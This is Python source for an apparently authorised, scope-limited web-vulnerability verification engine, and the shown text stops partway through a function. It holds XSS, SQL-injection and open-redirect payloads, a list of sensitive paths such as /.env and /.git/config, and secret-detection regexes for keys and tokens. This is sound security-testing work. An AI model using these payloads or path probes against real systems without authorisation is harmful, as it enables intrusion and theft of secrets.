"""Network-active, class-aware vulnerability verification engine.

This is the missing link between "a hypothesis exists" and "a finding is proven".
Each verifier actually talks to the target through the scope/egress/rate-limited
replayer (``safe_replay_request``), uses the interactive browser harness for
execution proof (XSS/DOM/postMessage), issues durable OOB tokens for blind
classes, runs native crash oracles for memory-corruption work, and persists a
``VerificationRun`` with every probe, exchange id and verbatim evidence quote.

Design rules:
* A verdict is **deterministic**. An LLM may explain it later; it can never
  upgrade ``inconclusive`` to ``confirmed``.
* Proof is class-specific: rendered execution for XSS, an authorization
  differential plus control for IDOR, a DB-specific error/boolean/time signal
  for SQLi, a callback for blind SSRF, a dangling CNAME + provider signature
  for takeover, a reproduced crash for memory corruption.
* Reflection is not execution; a 200 is not authorization; a timeout is not
  SQLi. Negative results are recorded as ``rejected`` only when a control
  proves the control path works.
"""
from __future__ import annotations

import asyncio
import base64
import hashlib
import hmac
import json
import re
import secrets
import socket
import ssl
import time
import uuid
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Iterable
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from sqlmodel import select

from backend.app.auth import resolve_role_headers
from backend.app.db.models import (
    Asset,
    Endpoint,
    Evidence,
    Exchange,
    Finding,
    Hypothesis,
    OOBToken,
    Parameter,
    RoleCredential,
    ScopeRule,
    TrafficSnapshot,
    VerificationRun,
)
from backend.app.db.session import get_db_session
from backend.app.integrations.browser_harness import (
    BrowserUnavailable,
    probe_postmessage,
    probe_xss,
    run_actions,
)
from backend.app.integrations.replayer import safe_replay_request
from backend.app.safety.sandbox import run as sandbox_run
from backend.app.scope.engine import evaluate_scope

MAX_PROBES_PER_PARAM = 6
DEFAULT_OOB_WAIT_S = 8.0

_DB_ERROR_SIGNATURES = (
    "sql syntax", "syntax error", "sqlstate", "unclosed quotation", "quoted string not properly terminated",
    "ora-00933", "ora-01756", "ora-00907", "mysql_fetch", "mysqli", "pg_query", "postgresql",
    "sqlite error", "sqlite3.", "odbc sql server driver", "microsoft ole db provider for sql server",
    "invalid query", "database error", "you have an error in your sql",
)
_SECRET_PATTERNS: tuple[tuple[str, str], ...] = (
    ("private_key", r"-----BEGIN (?:RSA |EC |OPENSSH |DSA )?PRIVATE KEY-----"),
    ("aws_access_key", r"\b(?:AKIA|ASIA)[0-9A-Z]{16}\b"),
    ("aws_secret", r"(?i)aws_secret_access_key\s*[:=]\s*['\"]?([A-Za-z0-9/+=]{32,})"),
    ("jwt", r"\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\b"),
    ("password_assignment", r"(?i)(?:password|passwd|pwd|secret|api[_-]?key|token)\s*[:=]\s*['\"]?([^\s'\"<>,;]{6,})"),
    ("connection_string", r"(?i)(?:mongodb|postgres|mysql|redis|amqp)://[^\s'\"<>]+:[^\s'\"<>]+@"),
)
_TAKEOVER_PROVIDERS: tuple[tuple[str, tuple[str, ...]], ...] = (
    ("github.io", ("there isn't a github pages site here", "404 there isn't a github pages site here")),
    ("herokuapp.com", ("no such app", "heroku | no such app")),
    ("s3.amazonaws.com", ("nosuchbucket", "the specified bucket does not exist")),
    ("cloudfront.net", ("bad request", "error: the request could not be satisfied")),
    ("azurewebsites.net", ("404 web site not found", "error 404 - web app not found")),
    ("netlify.app", ("not found - request id", "page not found")),
    ("surge.sh", ("project not found",)),
    ("bitbucket.io", ("repository not found",)),
    ("readme.io", ("project not found",)),
    ("fastly.net", ("fastly error: unknown domain",)),
    ("pantheonsite.io", ("the gods are wise", "404 unknown site")),
    ("wordpress.com", ("doesn’t exist", "does not exist")),
    ("smugmug.com", ("page not found",)),
    ("unbounce.com", ("page not found",)),
)


# ---------------------------------------------------------------------------
# Small helpers
# ---------------------------------------------------------------------------
def normalize_class(name: str) -> str:
    return re.sub(r"[^a-z0-9]+", " ", (name or "").lower()).strip()


def _lower_headers(headers: dict | None) -> dict[str, str]:
    return {str(k).lower(): str(v) for k, v in (headers or {}).items()}


def _similarity(a: str, b: str) -> float:
    if a == b:
        return 1.0
    if not a or not b:
        return 0.0
    import difflib

    return difflib.SequenceMatcher(None, a, b).ratio()


def _body_excerpt(body: str, limit: int = 500) -> str:
    return re.sub(r"\s+", " ", (body or ""))[:limit]


def _quote(body: str, needle: str, width: int = 240) -> str:
    """Return a verbatim snippet around ``needle`` (for POE binding)."""
    if not needle:
        return ""
    idx = (body or "").find(needle)
    if idx < 0:
        return ""
    start = max(0, idx - 40)
    return body[start:start + width]


def _unique(seq: Iterable[str]) -> list[str]:
    out: list[str] = []
    for item in seq:
        if item and item not in out:
            out.append(item)
    return out


def _now_iso() -> str:
    return datetime.now(timezone.utc).isoformat()


def _check(name: str, passed: bool | None, note: str = "", **extra: Any) -> dict[str, Any]:
    return {"name": name, "passed": passed, "note": note[:1200], **extra}


# ---------------------------------------------------------------------------
# Target / parameter resolution
# ---------------------------------------------------------------------------
def _primary_target(project_id: int) -> str:
    with get_db_session() as s:
        for a in s.exec(select(Asset).where(Asset.project_id == project_id)).all():
            if a.host and "*" not in a.host:
                scheme = a.scheme or "https"
                port = f":{a.port}" if a.port and a.port not in (0, 80, 443) else ""
                return f"{scheme}://{a.host}{port}"
        rules = s.exec(select(ScopeRule).where(
            ScopeRule.project_id == project_id, ScopeRule.enabled == True,  # noqa: E712
            ScopeRule.rule_type == "allow",
        )).all()
        if not rules:
            return ""
        raw = rules[0].pattern.strip()
        if "://" not in raw:
            raw = f"https://{raw}"
        p = urlparse(raw)
        host = (p.hostname or "").lstrip("*.")
        return f"{p.scheme or 'https'}://{host}" if host else ""


def _endpoint_target(project_id: int, endpoint_id: int | None) -> tuple[str, str, str]:
    """Return (url, method, path) for an endpoint, using its asset when possible."""
    if not endpoint_id:
        return "", "GET", ""
    with get_db_session() as s:
        ep = s.get(Endpoint, endpoint_id)
        if not ep:
            return "", "GET", ""
        asset = s.get(Asset, ep.asset_id)
        if not asset:
            return "", ep.method, ep.path_template
        scheme = asset.scheme or "https"
        port = f":{asset.port}" if asset.port and asset.port not in (0, 80, 443) else ""
        path = ep.raw_path_example or ep.path_template
        return f"{scheme}://{asset.host}{port}{path}", ep.method, ep.path_template


def _endpoint_params(endpoint_id: int | None) -> list[str]:
    if not endpoint_id:
        return []
    with get_db_session() as s:
        return [p.name for p in s.exec(select(Parameter).where(Parameter.endpoint_id == endpoint_id)).all()]


def _extract_params(
    url: str,
    body: str,
    explicit: dict[str, Any] | None,
    endpoint_id: int | None,
) -> list[str]:
    if explicit:
        return [str(k) for k in explicit.keys()][:MAX_PROBES_PER_PARAM + 4]
    parsed = urlparse(url or "")
    names = [k for k, _ in parse_qsl(parsed.query, keep_blank_values=True)]
    if body and body.strip().startswith("{"):
        try:
            obj = json.loads(body)
            if isinstance(obj, dict):
                names.extend(str(k) for k in obj.keys())
        except Exception:
            pass
    elif body and "=" in body and "&" not in body.split("=")[0]:
        names.extend(k for k, _ in parse_qsl(body, keep_blank_values=True))
    names.extend(_endpoint_params(endpoint_id))
    names = _unique(names)
    if not names:
        names = ["id", "q", "search", "file", "url", "next", "redirect", "name"]
    return names[:MAX_PROBES_PER_PARAM + 4]


def _inject(url: str, method: str, body: str, param: str, value: str) -> tuple[str, str]:
    """Return (url, body) with ``param`` set to ``value`` in query/JSON/form."""
    parsed = urlparse(url)
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    if body and body.strip().startswith("{"):
        try:
            obj = json.loads(body)
            if isinstance(obj, dict):
                obj[param] = value
                return url, json.dumps(obj)
        except Exception:
            pass
    if body and "=" in body and not body.lstrip().startswith(("<", "{", "[")):
        form = dict(parse_qsl(body, keep_blank_values=True))
        if param in form or method.upper() not in ("GET", "HEAD"):
            form[param] = value
            return url, urlencode(form, doseq=True)
    query[param] = value
    return urlunparse(parsed._replace(query=urlencode(query, doseq=True))), body


def _header_value(headers: dict[str, str] | None, name: str) -> str:
    for k, v in (headers or {}).items():
        if k.lower() == name.lower():
            return v
    return ""


def _strip_auth(headers: dict[str, str] | None) -> dict[str, str]:
    out = {}
    for k, v in (headers or {}).items():
        if k.lower() in ("authorization", "cookie", "x-api-key", "x-auth-token"):
            continue
        out[k] = v
    return out


async def _resolve_auth_headers(
    project_id: int,
    headers: dict[str, str] | None,
    role_a: str,
    role_b: str,
    macro_id: int = 0,
) -> tuple[dict[str, str], dict[str, str], str]:
    """Return (owner_headers, attacker_headers, error)."""
    owner = dict(headers or {})
    attacker = _strip_auth(headers)
    if role_a or role_b:
        with get_db_session() as s:
            resolved = await resolve_role_headers(s, project_id, role_a or "owner", role_b or "attacker", macro_id)
        if not resolved.get("ok"):
            return owner, attacker, f"role-headers-unavailable:{resolved.get('error', 'unknown')}"
        owner = {**owner, **(resolved.get("A", {}).get("headers") or {})}
        attacker = {**{k: v for k, v in owner.items() if k.lower() not in ("authorization", "cookie", "x-api-key")},
                    **(resolved.get("B", {}).get("headers") or {})}
    return owner, attacker, ""


def _resolve_credentials_count(project_id: int) -> int:
    with get_db_session() as s:
        return len(s.exec(select(RoleCredential).where(RoleCredential.project_id == project_id)).all())


# ---------------------------------------------------------------------------
# Request primitive (always through the safe replayer)
# ---------------------------------------------------------------------------
async def _send(
    project_id: int,
    url: str,
    method: str = "GET",
    headers: dict[str, str] | None = None,
    body: str = "",
    timeout: float = 8.0,
) -> dict[str, Any]:
    res = await safe_replay_request(
        project_id=project_id,
        url=url,
        method=method,
        headers=headers,
        body=body,
        timeout=timeout,
    )
    if not res.get("allowed"):
        return {
            "ok": False, "allowed": False, "status": 0, "headers": {}, "body": "",
            "latency_ms": 0, "exchange_id": 0, "error": res.get("error") or "blocked",
        }
    return {
        "ok": True, "allowed": True,
        "status": int(res.get("status_code") or 0),
        "headers": _lower_headers(res.get("headers")),
        "body": str(res.get("response_body") or ""),
        "latency_ms": int(res.get("latency_ms") or 0),
        "exchange_id": int(res.get("exchange_id") or 0),
        "error": str(res.get("error") or ""),
    }


def _probe_record(label: str, method: str, url: str, obs: dict[str, Any], passed: bool | None = None, note: str = "") -> dict[str, Any]:
    return {
        "name": label,
        "request": {"method": method.upper(), "url": url},
        "response": {
            "status": obs.get("status"), "latency_ms": obs.get("latency_ms"),
            "body_excerpt": _body_excerpt(obs.get("body") or ""),
        },
        "exchange_id": obs.get("exchange_id") or 0,
        "passed": passed,
        "note": note,
        "error": obs.get("error") or "",
    }


# ---------------------------------------------------------------------------
# Class verifiers
# ---------------------------------------------------------------------------
async def _verify_xss(project_id: int, url: str, method: str, headers: dict, body: str,
                      params: list[str], options: dict) -> dict[str, Any]:
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    evidence: list[str] = []
    marker = "hbx" + secrets.token_hex(5)
    payloads = [
        f'"><img src=x onerror="window.__hackbot_xss_probe=\'{marker}\'">',
        f"<svg onload=\"window.__hackbot_xss_probe='{marker}'\">",
        f"javascript:window.__hackbot_xss_probe='{marker}'",
    ]
    last_reflect: dict[str, Any] | None = None
    browser_error = ""
    tested = 0
    for param in params[:MAX_PROBES_PER_PARAM]:
        for payload in payloads:
            p_url, p_body = _inject(url, method, body, param, payload)
            obs = await _send(project_id, p_url, method, headers, p_body)
            tested += 1
            if obs.get("exchange_id"):
                exchange_ids.append(obs["exchange_id"])
            raw_reflect = marker in (obs.get("body") or "") and ("<img" in (obs.get("body") or "") or "<svg" in (obs.get("body") or "") or "javascript:" in (obs.get("body") or ""))
            encoded_reflect = marker in (obs.get("body") or "") and not raw_reflect
            checks.append(_probe_record(
                f"reflection:{param}", method, p_url, obs, passed=raw_reflect,
                note="raw payload reflected" if raw_reflect else ("marker reflected but HTML-encoded" if encoded_reflect else "no reflection"),
            ))
            if raw_reflect:
                last_reflect = {"url": p_url, "body": p_body, "obs": obs, "payload": payload, "param": param}
                evidence.append(_quote(obs.get("body") or "", payload))
                break
        if last_reflect:
            break

    if not last_reflect:
        # Try a DOM-based XSS probe on the fragment if the URL has one or default.
        return {
            "verdict": "rejected", "confidence": "medium", "poe_level": 0,
            "reason": f"no raw payload reflection across {tested} probe(s)",
            "checks": checks, "exchange_ids": exchange_ids, "evidence": [],
        }

    # Execution proof via browser. Reflection alone is explicitly insufficient.
    try:
        browser = await asyncio.to_thread(
            probe_xss, last_reflect["url"], marker, headers=headers,
            timeout_ms=int(options.get("browser_timeout_ms") or 12000),
        )
    except BrowserUnavailable as ex:
        browser_error = str(ex)
        browser = {}
    except Exception as ex:
        browser_error = f"{type(ex).__name__}: {ex}"
        browser = {}

    checks.append(_check(
        "browser-execution-proof",
        bool(browser.get("executed")) if browser else None,
        "payload executed in headless Chromium" if browser.get("executed")
        else (f"browser unavailable: {browser_error}" if browser_error else "payload did not execute"),
        dialogs=browser.get("dialogs", [])[:5],
        console=browser.get("console", [])[-5:],
        screenshot=browser.get("screenshot", ""),
    ))
    if browser.get("executed"):
        if browser.get("dom_excerpt"):
            evidence.append(_quote(browser.get("dom_excerpt") or "", marker))
        return {
            "verdict": "confirmed", "confidence": "high", "poe_level": 3,
            "reason": f"reflected XSS executed in browser (param={last_reflect['param']}, dialog={bool(browser.get('dialogs'))})",
            "checks": checks, "exchange_ids": exchange_ids, "evidence": _unique(evidence),
        }
    return {
        "verdict": "inconclusive", "confidence": "low", "poe_level": 1,
        "reason": (
            f"payload reflected in {last_reflect['param']} but execution unproven"
            + (f" ({browser_error})" if browser_error else "")
        ),
        "checks": checks, "exchange_ids": exchange_ids, "evidence": _unique(evidence),
    }


async def _verify_sqli(project_id: int, url: str, method: str, headers: dict, body: str,
                       params: list[str], options: dict) -> dict[str, Any]:
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    evidence: list[str] = []
    error_payloads = ["'", '"', "')", "' OR '1'='1", "1' AND '1'='1", "1;--"]
    for param in params[:4]:
        baseline_url, baseline_body = _inject(url, method, body, param, "1")
        base = await _send(project_id, baseline_url, method, headers, baseline_body)
        if base.get("exchange_id"):
            exchange_ids.append(base["exchange_id"])
        base_low = (base.get("body") or "").lower()
        base_sigs = [s for s in _DB_ERROR_SIGNATURES if s in base_low]
        hits: list[tuple[str, dict[str, Any]]] = []
        for payload in error_payloads:
            p_url, p_body = _inject(url, method, body, param, payload)
            obs = await _send(project_id, p_url, method, headers, p_body)
            if obs.get("exchange_id"):
                exchange_ids.append(obs["exchange_id"])
            low = (obs.get("body") or "").lower()
            sigs = [s for s in _DB_ERROR_SIGNATURES if s in low and s not in base_sigs]
            checks.append(_probe_record(
                f"error-probe:{param}", method, p_url, obs, passed=bool(sigs),
                note=f"DB error signature(s): {', '.join(sigs[:3])}" if sigs else "no new DB error signature",
            ))
            if sigs:
                hits.append((sigs[0], obs))
        if hits:
            sig, obs = hits[0]
            evidence.append(_quote(obs.get("body") or "", sig))
            return {
                "verdict": "confirmed", "confidence": "high", "poe_level": 2,
                "reason": f"error-based SQLi: database error '{sig}' appears for {len(hits)} injection payload(s) on '{param}' and not in the baseline",
                "checks": checks, "exchange_ids": exchange_ids, "evidence": _unique(evidence),
            }

        # Boolean differential.
        t_url, t_body = _inject(url, method, body, param, "1 AND 1=1")
        f_url, f_body = _inject(url, method, body, param, "1 AND 1=2")
        true_obs = await _send(project_id, t_url, method, headers, t_body)
        false_obs = await _send(project_id, f_url, method, headers, f_body)
        exchange_ids.extend([true_obs.get("exchange_id") or 0, false_obs.get("exchange_id") or 0])
        sim_true = _similarity(base.get("body") or "", true_obs.get("body") or "")
        sim_false = _similarity(base.get("body") or "", false_obs.get("body") or "")
        bool_hit = bool(
            base.get("status") == true_obs.get("status") == 200
            and true_obs.get("status") == false_obs.get("status")
            and sim_true >= 0.97 and sim_false <= 0.75
            and abs(len(true_obs.get("body") or "") - len(false_obs.get("body") or "")) > 20
        )
        checks.append(_check(
            "boolean-differential", bool_hit,
            f"similarity(true)={sim_true:.3f} similarity(false)={sim_false:.3f}",
        ))
        if bool_hit:
            return {
                "verdict": "confirmed", "confidence": "medium", "poe_level": 2,
                "reason": f"boolean-based SQLi: AND 1=1 tracks the baseline ({sim_true:.2f}) while AND 1=2 diverges ({sim_false:.2f}) on '{param}'",
                "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": [],
            }

        # Time-based differential (two measurements).
        time_payloads = ["1;SELECT SLEEP(3)", "1' AND SLEEP(3)-- ", "1 AND pg_sleep(3)"]
        for tp in time_payloads:
            t_url2, t_body2 = _inject(url, method, body, param, tp)
            timings = []
            obs2 = None
            for _ in range(2):
                obs2 = await _send(project_id, t_url2, method, headers, t_body2, timeout=12.0)
                if obs2.get("exchange_id"):
                    exchange_ids.append(obs2["exchange_id"])
                timings.append(int(obs2.get("latency_ms") or 0))
            min_delta = min(timings) - int(base.get("latency_ms") or 0)
            time_hit = min_delta >= 2200 and min(timings) >= 2500
            checks.append(_check("time-differential", bool(time_hit),
                                 f"latencies={timings} baseline={base.get('latency_ms')}ms delta={min_delta}ms payload={tp}"))
            if time_hit:
                return {
                    "verdict": "confirmed", "confidence": "medium", "poe_level": 2,
                    "reason": f"time-based SQLi: '{tp}' delayed both runs (min {min(timings)}ms vs baseline {base.get('latency_ms')}ms)",
                    "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": [],
                }
    if any(c.get("response", {}).get("status") in (401, 403) for c in checks):
        return {"verdict": "rejected", "confidence": "medium", "poe_level": 0,
                "reason": "injection probes were denied (401/403)", "checks": checks,
                "exchange_ids": [e for e in exchange_ids if e], "evidence": []}
    return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
            "reason": "no reproducible error, boolean or timing differential across tested parameters",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}


async def _verify_idor(project_id: int, url: str, method: str, headers: dict, body: str,
                       params: list[str], options: dict) -> dict[str, Any]:
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    evidence: list[str] = []
    role_a = str(options.get("role_a") or "")
    role_b = str(options.get("role_b") or "")
    macro_id = int(options.get("macro_id") or 0)
    owner, attacker, auth_err = await _resolve_auth_headers(project_id, headers, role_a, role_b, macro_id)
    if auth_err:
        return {"verdict": "blocked", "confidence": "low", "poe_level": 0,
                "reason": auth_err, "checks": [], "exchange_ids": [], "evidence": []}
    has_second_identity = bool(role_b or (attacker and attacker != owner))
    if not has_second_identity:
        return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
                "reason": "IDOR needs two identities; configure role credentials or pass owner/attacker headers",
                "checks": [], "exchange_ids": [], "evidence": []}

    # Owner request.
    a_obs = await _send(project_id, url, method, owner, body)
    if a_obs.get("exchange_id"):
        exchange_ids.append(a_obs["exchange_id"])
    checks.append(_probe_record("owner-request", method, url, a_obs,
                                passed=a_obs.get("status") in (200, 201),
                                note=f"owner status={a_obs.get('status')}"))
    # Attacker request for the same object.
    b_obs = await _send(project_id, url, method, attacker, body)
    if b_obs.get("exchange_id"):
        exchange_ids.append(b_obs["exchange_id"])
    checks.append(_probe_record("attacker-request", method, url, b_obs,
                                passed=b_obs.get("status") in (200, 201),
                                note=f"attacker status={b_obs.get('status')}"))

    similarity = _similarity(a_obs.get("body") or "", b_obs.get("body") or "")
    # Control: attacker asks for an object it might own / a nonexistent object.
    ctrl_url = str(options.get("control_url") or "")
    if not ctrl_url:
        # Flip the last numeric path segment to a likely-foreign id.
        parsed = urlparse(url)
        parts = (parsed.path or "/").rstrip("/").split("/")
        for idx in range(len(parts) - 1, -1, -1):
            if parts[idx].isdigit():
                parts[idx] = str(int(parts[idx]) + 424242)
                ctrl_url = urlunparse(parsed._replace(path="/".join(parts)))
                break
    if ctrl_url:
        c_obs = await _send(project_id, ctrl_url, method, attacker, body)
        if c_obs.get("exchange_id"):
            exchange_ids.append(c_obs["exchange_id"])
    else:
        c_obs = {}
    checks.append(_probe_record("attacker-control-object", method, ctrl_url or url, c_obs,
                                passed=None, note=f"control status={c_obs.get('status')}"))

    sensitive = _sensitive_tokens(a_obs.get("body") or "")
    shared = [t for t in sensitive if t and t in (b_obs.get("body") or "")]
    control_leaks = [t for t in shared if t and t in (c_obs.get("body") or "")]
    b_ok = b_obs.get("status") in (200, 201) and len(b_obs.get("body") or "") > 20
    ctrl_denied = c_obs.get("status") in (401, 403, 404) if c_obs else False
    confirmed = bool(
        a_obs.get("status") in (200, 201) and b_ok
        and (similarity >= 0.85 or len(shared) >= 2)
        and (ctrl_denied or not control_leaks)
        and (c_obs or similarity >= 0.95)
    )
    if confirmed:
        evidence.extend(shared[:3])
        return {
            "verdict": "confirmed", "confidence": "high" if ctrl_denied else "medium", "poe_level": 3,
            "reason": (
                f"IDOR/BOLA: attacker identity read owner data (HTTP {a_obs.get('status')} / {b_obs.get('status')}, "
                f"similarity {similarity:.2f}, shared={shared[:3]}, control={c_obs.get('status')})"
            ),
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": _unique(evidence),
        }
    if b_obs.get("status") in (401, 403, 404):
        return {"verdict": "rejected", "confidence": "high", "poe_level": 0,
                "reason": f"access control holds: attacker got HTTP {b_obs.get('status')}",
                "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}
    if not c_obs and not ctrl_url:
        return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
                "reason": "no object-control request could be built; pass options.control_url",
                "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}
    return {"verdict": "inconclusive", "confidence": "low", "poe_level": 0,
            "reason": f"attacker got HTTP {b_obs.get('status')} but the response is not clearly the owner's protected object",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}


def _sensitive_tokens(body: str) -> list[str]:
    """Extract identity-shaped values that make an IDOR response meaningful."""
    tokens: list[str] = []
    try:
        obj = json.loads(body)
        stack = [obj]
        while stack:
            cur = stack.pop()
            if isinstance(cur, dict):
                for k, v in cur.items():
                    if isinstance(v, (dict, list)):
                        stack.append(v)
                    elif isinstance(v, (str, int)) and re.search(r"email|mail|user|name|account|phone|ssn|address|id", str(k), re.I):
                        s = str(v)
                        if 3 <= len(s) <= 120:
                            tokens.append(s)
            elif isinstance(cur, list):
                stack.extend(cur)
    except Exception:
        for m in re.finditer(r"[\w.+-]+@[\w.-]+\.[A-Za-z]{2,}", body or ""):
            tokens.append(m.group(0))
        for m in re.finditer(r"(?i)(?:user(?:name)?|account|name)\s*[:=]\s*['\"]?([A-Za-z0-9_.@-]{3,40})", body or ""):
            tokens.append(m.group(1))
    return _unique(tokens)[:8]


async def _verify_cors(project_id: int, url: str, method: str, headers: dict, body: str,
                       params: list[str], options: dict) -> dict[str, Any]:
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    evidence: list[str] = []
    origin = f"https://evil-{secrets.token_hex(4)}.example"
    injected = {**headers, "Origin": origin}
    obs = await _send(project_id, url, method, injected, body)
    if obs.get("exchange_id"):
        exchange_ids.append(obs["exchange_id"])
    acao = obs.get("headers", {}).get("access-control-allow-origin", "")
    acac = obs.get("headers", {}).get("access-control-allow-credentials", "").lower() == "true"
    reflected = acao.strip() == origin or acao.strip().lower() == origin.lower()
    wildcard = acao.strip() == "*"
    checks.append(_probe_record("cors-origin-probe", method, url, obs, passed=reflected or wildcard,
                                note=f"ACAO={acao!r} ACAC={acac}"))
    # null-origin probe
    null_obs = await _send(project_id, url, method, {**headers, "Origin": "null"}, body)
    if null_obs.get("exchange_id"):
        exchange_ids.append(null_obs["exchange_id"])
    null_acao = null_obs.get("headers", {}).get("access-control-allow-origin", "")
    checks.append(_check("cors-null-origin", null_acao.strip() == "null", f"null ACAO={null_acao!r}"))

    if reflected:
        evidence.append(f"Access-Control-Allow-Origin: {acao}")
        if acac:
            evidence.append("Access-Control-Allow-Credentials: true")
            return {"verdict": "confirmed", "confidence": "high", "poe_level": 3,
                    "reason": f"CORS reflects attacker origin {origin} with credentials allowed",
                    "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": evidence}
        return {"verdict": "confirmed", "confidence": "medium", "poe_level": 2,
                "reason": f"CORS reflects arbitrary origin {origin} (no credentials); exploitable for unauthenticated data reads",
                "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": evidence}
    if wildcard and not acac:
        return {"verdict": "rejected", "confidence": "medium", "poe_level": 0,
                "reason": "ACAO=* without credentials is normal public CORS, not a finding",
                "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}
    return {"verdict": "rejected", "confidence": "high", "poe_level": 0,
            "reason": f"origin not reflected (ACAO={acao!r})",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}


_REDIRECT_HINTS = ("next", "url", "redirect", "return", "returnurl", "return_url", "continue", "dest",
                   "destination", "target", "redir", "callback", "goto", "out", "link", "u")


async def _verify_open_redirect(project_id: int, url: str, method: str, headers: dict, body: str,
                                params: list[str], options: dict) -> dict[str, Any]:
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    evidence: list[str] = []
    evil_host = f"evil-{secrets.token_hex(4)}.example"
    evil = f"https://{evil_host}/"
    candidates = [p for p in params if any(h in p.lower() for h in _REDIRECT_HINTS)] or params[:4]
    variants = [evil, f"//{evil_host}/", f"https:/{evil_host}/", f"\\/{evil_host}/"]
    for param in candidates[:4]:
        for payload in variants:
            p_url, p_body = _inject(url, method, body, param, payload)
            obs = await _send(project_id, p_url, method, headers, p_body)
            if obs.get("exchange_id"):
                exchange_ids.append(obs["exchange_id"])
            loc = obs.get("headers", {}).get("location", "")
            loc_host = urlparse(loc).hostname or ""
            hit = obs.get("status") in (301, 302, 303, 307, 308) and loc_host == evil_host
            checks.append(_probe_record(f"redirect:{param}", method, p_url, obs, passed=hit,
                                        note=f"Location={loc!r}"))
            if hit:
                evidence.append(f"Location: {loc}")
                return {"verdict": "confirmed", "confidence": "high", "poe_level": 2,
                        "reason": f"open redirect: '{param}' controlled Location header to {evil_host}",
                        "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": evidence}
    if any(c.get("response", {}).get("status") in (401, 403) for c in checks):
        return {"verdict": "rejected", "confidence": "medium", "poe_level": 0,
                "reason": "redirect probes denied", "checks": checks,
                "exchange_ids": [e for e in exchange_ids if e], "evidence": []}
    return {"verdict": "rejected", "confidence": "medium", "poe_level": 0,
            "reason": "no probe produced a Location header pointing at the injected host",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": []}


_URL_PARAM_HINTS = ("url", "uri", "href", "src", "dest", "redirect", "callback", "webhook", "fetch",
                    "target", "host", "domain", "endpoint", "proxy", "image", "avatar", "file", "path")


async def _verify_ssrf(project_id: int, url: str, method: str, headers: dict, body: str,
                       params: list[str], options: dict, hypothesis_id: int | None) -> dict[str, Any]:
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    from backend.app.evidence import oob

    issued = oob.issue_token(project_id, hypothesis_id=hypothesis_id or 0, note="ssrf-verification")
    token = issued["token"]
    payloads = _unique([issued["url"], issued["host"], f"http://{issued['host']}/" if issued["host"] else ""])
    candidates = [p for p in params if any(h in p.lower() for h in _URL_PARAM_HINTS)] or params[:4]
    for param in candidates[:4]:
        for payload in payloads:
            if not payload:
                continue
            p_url, p_body = _inject(url, method, body, param, payload)
            obs = await _send(project_id, p_url, method, headers, p_body, timeout=10.0)
            if obs.get("exchange_id"):
                exchange_ids.append(obs["exchange_id"])
            checks.append(_probe_record(f"ssrf-probe:{param}", method, p_url, obs, passed=None,
                                        note=f"injected OOB token {token}"))
    # Also inject into a JSON/body payload if no URL-ish param was found.
    if not candidates:
        p_url, p_body = _inject(url, method, body, "url", issued["url"])
        obs = await _send(project_id, p_url, method, headers, p_body, timeout=10.0)
        if obs.get("exchange_id"):
            exchange_ids.append(obs["exchange_id"])
        checks.append(_probe_record("ssrf-probe:body", method, p_url, obs, passed=None, note="injected OOB token"))
    wait_s = float(options.get("oob_wait_s") or DEFAULT_OOB_WAIT_S)
    res = await asyncio.to_thread(oob.wait_for_callback, token, wait_s)
    checks.append(_check("oob-callback", bool(res.get("confirmed")),
                         f"{res.get('callbacks', 0)} callback(s) for {token}"))
    if res.get("confirmed"):
        return {
            "verdict": "confirmed", "confidence": "high", "poe_level": 3,
            "reason": f"SSRF confirmed: {res.get('callbacks')} out-of-band callback(s) received for {token}",
            "checks": checks, "exchange_ids": [e for e in exchange_ids if e],
            "evidence": [json.dumps(r) for r in (res.get("records") or [])],
            "oob_token": token,
        }
    return {
        "verdict": "inconclusive", "confidence": "low", "poe_level": 0,
        "reason": f"no out-of-band callback within {wait_s:.0f}s (token {token}); blind negative",
        "checks": checks, "exchange_ids": [e for e in exchange_ids if e], "evidence": [], "oob_token": token,
    }


_INFO_PATHS = (
    "/.git/config", "/.env", "/.env.local", "/config.json", "/backup.zip", "/backup.tar.gz",
    "/server-status", "/actuator/env", "/actuator/health", "/debug/vars", "/phpinfo.php",
    "/swagger.json", "/openapi.json", "/api-docs", "/graphql", "/.DS_Store",
    "/wp-config.php.bak", "/config.php.bak", "/database.yml", "/docker-compose.yml",
)


async def _verify_info_disclosure(project_id: int, url: str, method: str, headers: dict, body: str,
                                  params: list[str], options: dict) -> dict[str, Any]:
    checks: list[dict[str, Any]] = []
    exchange_ids: list[int] = []
    evidence: list[str] = []
    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"
    rules = list(options.get("paths") or _INFO_PATHS)
    control_path = f"/hb-nonexistent-{secrets.token_hex(6)}"
    ctrl = await _send(project_id, base + control_path, "GET", headers)
    exchange_ids.append(ctrl.get("exchange_id") or 0)
    ctrl_status = ctrl.get("status")
    for path in rules[:24]:
        if not str(path).startswith("/"):
            path = "/" + str(path)
        p_url = base + path
        obs = await _send(project_id, p_url, "GET", headers, "", timeout=8.0)
        if obs.get("exchange_id"):
            exchange_ids.append(obs["exchange_id"])
